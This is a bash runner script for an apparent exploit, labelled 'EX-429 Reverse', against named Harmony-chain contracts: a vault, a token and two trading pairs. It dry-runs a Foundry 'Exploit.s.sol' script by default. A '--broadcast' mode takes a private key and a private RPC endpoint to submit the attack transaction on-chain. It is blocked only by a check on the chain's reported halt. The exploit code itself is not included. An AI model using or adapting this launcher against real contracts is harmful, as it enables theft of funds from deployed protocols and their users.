#!/usr/bin/env bash
set -euo pipefail

# EX-429 Reverse (Harmony) guarded runner. Default is DRY-RUN simulation; never broadcasts by default.
# Harmony L1 permanently halted at shard-0 block 93,624,315 (2026-09-10T14:41:43Z); --broadcast aborts.
# Usage: ./run.sh [status|dry-run|--broadcast]

MODE="${1:-dry-run}"
HERE="$(cd "$(dirname "$0")" && pwd)"
CHAIN_ID="1666600000"
FINAL_BLOCK="93624315"
VAULT="0x9a50FBc4914D920Dc54aF3B4AD4Ee38F7F72b9Ae"
MASTER="0xa385399b4De3B5F01A31b0e753F32e18e526db8f"
T2="0x5A24E33c1F3Ac55B96F818D40d0ad97F71b42658"

usage() { echo "Usage: $0 [status|dry-run|--broadcast]  (env: RPC_URL; --broadcast also CONFIRM_BROADCAST=YES + PRIVATE_KEY + PRIVATE_RPC_URL)"; }

if [[ "${MODE}" == "--help" || "${MODE}" == "-h" ]]; then usage; exit 0; fi
if [[ -z "${RPC_URL:-}" ]]; then echo "ABORT: RPC_URL env not set" >&2; exit 2; fi
RPC_CHAIN="$(cast chain-id --rpc-url "$RPC_URL")"
if [[ "$RPC_CHAIN" != "$CHAIN_ID" ]]; then echo "ABORT: RPC_URL chain id $RPC_CHAIN != $CHAIN_ID" >&2; exit 3; fi

preflight() {
  local head ts vault_code t2_code master reserve0 reserve1
  head="$(cast block-number --rpc-url "$RPC_URL")"
  ts="$(cast block "$head" --field timestamp --rpc-url "$RPC_URL" 2>/dev/null || echo '?')"
  vault_code="$(cast code "$VAULT" --rpc-url "$RPC_URL" | cast keccak)"
  t2_code="$(cast code "$T2" --rpc-url "$RPC_URL" | cast keccak)"
  reserve0="$(cast call 0x006d392B015D154F6580f68d659f803F0D22BcEE 'getReserves()(uint112,uint112,uint32)' --rpc-url "$RPC_URL" | head -1)"
  reserve1="$(cast call 0x513568F49e384811d7cf7E6de4DAa4dDC3c4a779 'getReserves()(uint112,uint112,uint32)' --rpc-url "$RPC_URL" | head -1)"
  echo "chain=$CHAIN_ID head_block=$head head_timestamp=$ts final_shard0_block=$FINAL_BLOCK"
  echo "vault_codehash=$vault_code"
  echo "t2_codehash=$t2_code"
  echo "pair_T2_WONE_token0_reserve=$reserve0 pair_UST_T2_token0_reserve=$reserve1"
  if [[ "$(cast block-number --rpc-url "$RPC_URL")" -le "$FINAL_BLOCK" ]]; then
    echo "HALTED: Harmony shard-0 has produced no block after 93,624,315; exploit is NOT executable now."
  fi
}

if [[ "$MODE" == "status" ]]; then
  preflight
  echo "status only; no transaction built or broadcast"
  exit 0
fi
if [[ "$MODE" != "dry-run" && "$MODE" != "--broadcast" ]]; then usage; exit 2; fi

if [[ "$MODE" == "--broadcast" ]]; then
  HEAD="$(cast block-number --rpc-url "$RPC_URL")"
  if [[ "$HEAD" -le "$FINAL_BLOCK" ]]; then
    echo "ABORT: Harmony L1 permanently halted at block $FINAL_BLOCK (head=$HEAD, timestamp 2026-09-10T14:41:43Z). NO-GO; no tx can be mined. Requires chain resume/fork (none planned)." >&2
    exit 10
  fi
  if [[ "${CONFIRM_BROADCAST:-}" != "YES" ]]; then echo "ABORT: --broadcast requires CONFIRM_BROADCAST=YES" >&2; exit 5; fi
  if [[ -z "${PRIVATE_KEY:-}" ]]; then echo "ABORT: --broadcast requires PRIVATE_KEY in env" >&2; exit 6; fi
  if [[ -z "${PRIVATE_RPC_URL:-}" ]]; then echo "ABORT: --broadcast requires PRIVATE_RPC_URL" >&2; exit 7; fi
  PRIV_CHAIN="$(cast chain-id --rpc-url "$PRIVATE_RPC_URL")"
  if [[ "$PRIV_CHAIN" != "$CHAIN_ID" ]]; then echo "ABORT: PRIVATE_RPC_URL chain id $PRIV_CHAIN != $CHAIN_ID" >&2; exit 3; fi
  preflight
  echo "BROADCASTING (only reachable if Harmony resumed blocks)..."
  cd "$HERE"
  forge script "$HERE/script/Exploit.s.sol:ExploitScript" --rpc-url "$PRIVATE_RPC_URL" --broadcast -vv
else
  echo "DRY-RUN simulation only (no broadcast; no key required)."
  preflight
  cd "$HERE"
  forge script "$HERE/script/Exploit.s.sol:ExploitScript" --rpc-url "$RPC_URL" -vv
fi
